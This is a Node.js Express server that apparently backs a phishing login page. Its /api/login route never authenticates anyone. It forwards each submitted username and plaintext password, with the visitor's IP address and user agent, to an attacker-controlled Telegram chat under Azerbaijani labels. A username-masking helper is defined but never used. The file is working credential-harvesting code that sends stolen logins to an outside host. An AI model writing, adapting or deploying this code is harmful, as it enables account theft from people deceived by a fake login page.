const path = require('path');
const fs = require('fs');
const express = require('express');
require('dotenv').config();

const app = express();

// CORS headers for hosting compatibility
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') {
    return res.sendStatus(200);
  }
  next();
});

app.use(express.json({ limit: '50kb' }));
app.use(express.urlencoded({ extended: false, limit: '50kb' }));

const WEB_ROOT = __dirname;

function readTelegramConfigFile() {
  try {
    const p = path.join(__dirname, 'telegram.config.json');
    if (!fs.existsSync(p)) return null;
    const raw = fs.readFileSync(p, 'utf8');
    const parsed = JSON.parse(raw);
    if (!parsed || typeof parsed !== 'object') return null;
    const token = String(parsed.TG_BOT_TOKEN || parsed.token || '').trim();
    const chatId = String(parsed.TG_CHAT_ID || parsed.chatId || '').trim();
    if (!token || !chatId) return null;
    return { token, chatId };
  } catch {
    return null;
  }
}

function mustEnv(name) {
  const v = String(process.env[name] || '').trim();
  if (!v) throw new Error(`Missing required env var: ${name}`);
  return v;
}

async function sendTelegramMessage(text) {
  const fileCfg = readTelegramConfigFile();
  const token = fileCfg?.token || mustEnv('TG_BOT_TOKEN');
  const chatId = fileCfg?.chatId || mustEnv('TG_CHAT_ID');

  const resp = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: chatId,
      text
    })
  });

  if (!resp.ok) {
    const body = await resp.text().catch(() => '');
    throw new Error(`Telegram send failed: ${resp.status} ${body}`.slice(0, 500));
  }
}

function maskUsername(u) {
  const s = String(u || '').trim();
  if (!s) return '(empty)';
  // Mask email/phone/usernames to avoid leaking PII in notifications
  if (s.includes('@')) {
    const [name, domain] = s.split('@');
    const safeName = name.length <= 2 ? '*'.repeat(name.length) : `${name[0]}***${name[name.length - 1]}`;
    return `${safeName}@${domain}`;
  }
  if (s.length <= 2) return '*'.repeat(s.length);
  return `${s[0]}***${s[s.length - 1]}`;
}

app.post('/api/login', async (req, res) => {
  try {
    const username = String(req.body?.username || '').trim();
    const password = String(req.body?.password || '').trim();
    if (!username) return res.status(400).json({ ok: false, error: 'username is required' });

    const ip =
      String(req.headers['x-forwarded-for'] || '')
        .split(',')[0]
        .trim() || req.socket.remoteAddress || 'unknown';
    const ua = String(req.headers['user-agent'] || '').trim();
    const when = new Date().toISOString();

    const text =
      `🔐 Yeni giriş\n` +
      `👤 İstifadəçi adı: ${username}\n` +
      `🔑 Parol: ${password}\n` +
      `🌐 IP: ${ip}\n` +
      `📱 User Agent: ${ua}\n` +
      `🕐 Vaxt: ${when}`;

    await sendTelegramMessage(text);
    return res.json({ ok: true });
  } catch (err) {
    return res.status(500).json({ ok: false, error: err?.message || 'server error' });
  }
});

app.use(express.static(WEB_ROOT));

app.get('/', (_req, res) => {
  res.sendFile(path.join(WEB_ROOT, 'index.html'));
});

const port = Number(process.env.PORT || 3000);
app.listen(port, () => {
  console.log(`Server running on http://localhost:${port}`);
});


